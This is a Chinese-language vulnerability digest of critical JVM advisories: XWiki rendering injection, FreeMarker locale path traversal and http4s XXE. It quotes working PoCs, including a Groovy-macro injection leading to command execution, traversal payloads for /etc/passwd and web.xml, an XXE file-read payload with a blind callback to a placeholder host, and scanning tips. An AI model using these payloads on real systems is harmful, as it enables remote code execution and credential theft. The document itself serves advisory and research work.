# 2026-11 JVM 模板/渲染引擎高危批次（MAVEN，60 天窗口）

> 来源：`fetch_ghsa_rest.py MAVEN --since 60d --min-cvss 9.0`。
> 说明：GitHub Advisory DB 对 maven 生态覆盖稀疏 —— 30 天窗口只有 2 条 critical 且 `cvss` 字段为 `null`，
> 放宽到 60 天才拿到 5 条有分值的。**结论：查 Java 漏洞别只盯 GHSA，要走 NVD + 厂商 Jira。**

## 一、XWiki 渲染引擎 Eval Injection（CVSS 9.9，CVE-2025-53837，GHSA-26vp-8gxg-v4pg，修 14.10.2 / 15.0-rc-1）

**根因**：rendering 输出被当 HTML macro 的内容**不做转义**直接拼进去，用户可以闭合 HTML macro 再注入 script macro，以**编程权限**执行。

**权限门槛极低**：任何能编辑**自己用户 profile** 的用户即可（不需要 admin）。

**完整 PoC**（官方 advisory 原文）：

在某文档里加一个 `XWiki.UIExtensionClass` 对象：

- 内容：
```
{{html wiki="true"}}~{~{~/~h~t~m~l~}~}~ ~{~{~c~a~c~h~e~}~}~{~{~g~r~o~o~v~y~}~}p~r~i~n~t~l~n~(~1~)~{~{~/~g~r~o~o~v~y~}~}~{~{~/~c~a~c~h~e~}~}{{/html}}
```
- extension point id：`org.xwiki.platform.html.head`
- extension id：`org.xwiki.myuser.test`
- extension scope：`current user`

触发：

```
GET <xwiki-server>/xwiki/bin/view/Main/?sheet=CKEditor.ContentSheet&xpage=plain
```

**判据**：输出以 `{{/html}} {{cache}}{{groovy}}println(1){{/groovy}}{{/cache}}` 开头（未转义，注入成功）；修复后是 ` 1</p>`。

**拿到 Groovy 后就是 RCE**：`println("id".execute().text)` → 对 wiki 全部内容有无限制读写。

**可用的 extension point**（版本而定）：
- `org.xwiki.platform.search.ui.docdoesnotexist`（XWiki 8.3M1+）
- `org.xwiki.platform.html.head`

**相关旧链**：GHSA-x764-ff8r-9hpx（XWiki 3.3M1 起的 user profile 路径）—— 老版本走 profile 就能打。

**扫描**：`/xwiki/bin/view/Main/` 存在即 XWiki；`/xwiki/rest/wikis` 探版本。

## 二、Apache FreeMarker 路径穿越（CVSS 9.1，CVE-2026-84939，GHSA-27j2-h3m2-8237，修 2.3.35）

**根因**：localized lookup（默认**开启**）用攻击者可控的 locale 标识符拼模板路径，不做归一化。

**影响**：2.2.0 – 2.3.34

**前置**：应用把用户输入当 locale 传进 FreeMarker。常见位置：

```
Accept-Language: ../../../../etc/passwd
?lang=..%2f..%2f..%2fWEB-INF%2fweb.xml
?locale=..%2F..%2F..%2F
```

**边界（官方明说）**：
- `FileTemplateLoader` 仍会挡住 `..` 逃出 `baseDir`
- 但其他 `TemplateLoader` 实现（自定义 loader、class loader wrapper、web context wrapper）不受此保护
- 所以**能不能读文件取决于 loader 类型**，先探 loader 行为再谈利用

**判据**：`Accept-Language: ../../..` 之后返回的模板不再是默认语言版本（内容变了 = 穿越生效）；
或错误栈里出现规范化后的外部路径。

**缓解**（无需升级）：关掉 localized lookup。

## 三、http4s-scala-xml XXE（CVSS 9.3，GHSA-cjx3-73hr-rpw7，修 0.24.1）

Scala 生态的 `http4s-scala-xml` 在解析 XML 时未禁用外部实体。

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<r>&x;</r>
```

**判据**：响应里出现 `/etc/passwd` 内容；或盲 XXE 时 DNS/HTTP 回连（`<!ENTITY % d SYSTEM "http://YOUR/dtd">`）。

**扩展**：`http4s` 常被当微服务网关，XXE 拿到文件后可读 `application.conf` 里的数据库口令和 JWT 密钥。

## 四、MAVEN 与 RubyGems 的数据稀疏结论

- **maven 30d critical = 2 条**（且 `cvss=null`），**60d = 5 条有分值**
- **rubygems 30d critical = 0 条**（`+0 条累计 0`）
- 不是脚本问题：`score = (a.get("cvss") or {}).get("score") or 0`，`null` 按 0 处理会被 9.0 门槛滤掉

**查 Java/Ruby 漏洞的正确口径**：

```text
Java:  NVD (cpe:2.3:a:vendor:product) + 厂商 Jira (jira.apache.org / issues.jenkins.io)
       + OSV (api.osv.dev/v1/query {"package":{"ecosystem":"Maven",...}})
Ruby:  rubygems.org/gems/<gem>/versions + OSV ecosystem "RubyGems"
GHSA 只覆盖主动提交的仓库，不是全量。
```

OSV 的批量查询接口（无 token，额度宽）：

```bash
curl -s https://api.osv.dev/v1/query -d '{"package":{"name":"log4j-core","ecosystem":"Maven"},"version":"2.14.0"}'
```
